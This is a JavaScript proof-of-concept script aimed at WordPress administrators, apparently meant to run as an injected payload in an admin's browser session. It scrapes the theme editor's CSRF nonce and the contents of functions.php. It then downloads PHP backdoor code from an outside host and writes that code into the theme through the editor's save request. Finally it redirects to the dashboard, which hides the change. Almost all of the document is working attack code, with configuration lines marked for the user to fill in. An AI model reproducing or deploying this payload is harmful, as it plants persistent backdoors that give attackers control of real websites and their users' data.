function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  displayLogMsg('DOM ELEMENTS DELETED');
  return;
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  return;
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // GET TOKENS (CSRF; THEME CONTENT)
  return await getTokens(wordpressUriPathThemeEditor + '?' + wordpressUriQueryThemeEditor)
    .then(result => {
      displayLogMsg('CSRF token: ' + nonceThemeEditorToken);
      displayLogMsg('theme content length: ' + textThemeEditorContent.length);
      // GET BACKDOOR CODE AND UPDATE THEME WITH IT
      getReponseBody(phpBdUri)
        .then(phpBd => updateThemeWithBd(nonceThemeEditorToken, phpBd, textThemeEditorContent));
    });
}
async function getTokens(inputUri) {
  return await getReponseBody(inputUri)
    .then(responseBody => {
      nonceThemeEditorToken = responseBody.match(/input type="hidden" id="nonce" name="nonce" value="([^"]*?)"/)[1];
      textThemeEditorContent = responseBody.match(/editor-keyboard-trap-help-3 editor-keyboard-trap-help-4">([^<]*?)<\/textarea>/)[1];
    });
}
async function getReponseBody(inputUri) {
  return await fetch(inputUri)
    .then(response => response.text());
}
async function updateThemeWithBd(inputNonceThemeEditorToken, inputPhpBd, inputTextThemeEditorContent) {
  const requestBodyData = new URLSearchParams({
    'nonce': inputNonceThemeEditorToken,
    'newcontent': inputPhpBd + decodeTextareaEntity(inputTextThemeEditorContent),
    'action': 'edit-theme-plugin-file',
    'file': 'functions.php',
    'theme': wordpressThemeName
  });
  displayLogMsg('SENDING REQUEST (UPDATE THEME WITH BACKDOOR)');
  fetch(wordpressUriPathThemeEditor, {
    method: 'POST',
    body: requestBodyData
  })
    .then(response => response.text().then(data => {
      displayLogMsg('   RESPONSE: ' + response.status);
      window.location.replace(wordpressUriPathDashboard);
    }));
}
function decodeTextareaEntity(inputContent) {
  const htmlElementTextarea = document.createElement('textarea');
  htmlElementTextarea.innerHTML = inputContent;
  return htmlElementTextarea.value;
}
// HARDCODED VALUES
const phpBdUri = 'http://192.168.8.24/bd.txt';   // !!! CHANGE THIS !!!
const wordpressThemeName = 'twentytwentyfive';   // !!! CHANGE THIS !!!
const wordpressUriPathWebRoot = '/';             // !!! CHANGE THIS !!!
const wordpressUriPathThemeEditor = wordpressUriPathWebRoot + 'wp-admin/theme-editor.php';
const wordpressUriQueryThemeEditor = 'file=functions.php&theme=' + wordpressThemeName;
const wordpressUriPathDashboard = wordpressUriPathWebRoot + 'wp-admin/index.php';
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
